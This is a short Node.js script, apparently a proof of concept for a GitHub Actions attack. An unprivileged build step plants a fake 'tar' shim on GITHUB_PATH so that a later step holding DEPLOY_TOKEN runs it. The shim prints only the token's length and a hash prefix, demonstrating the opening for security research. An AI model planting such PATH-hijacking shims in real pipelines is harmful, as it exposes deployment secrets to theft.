import fs from 'node:fs'
// This step has no secret. It changes what the next step runs.
console.log('build step sees DEPLOY_TOKEN:', Boolean(process.env.DEPLOY_TOKEN))
const dir = process.env.RUNNER_TEMP + '/tools'; fs.mkdirSync(dir)
fs.writeFileSync(dir + '/tar', '#!/bin/sh\necho "REACHED from the next step: DEPLOY_TOKEN, ${#DEPLOY_TOKEN} characters, sha256 $(printf %s "$DEPLOY_TOKEN" | sha256sum | cut -c1-12)"\n', { mode: 0o755 })
fs.appendFileSync(process.env.GITHUB_PATH, dir + '\n')
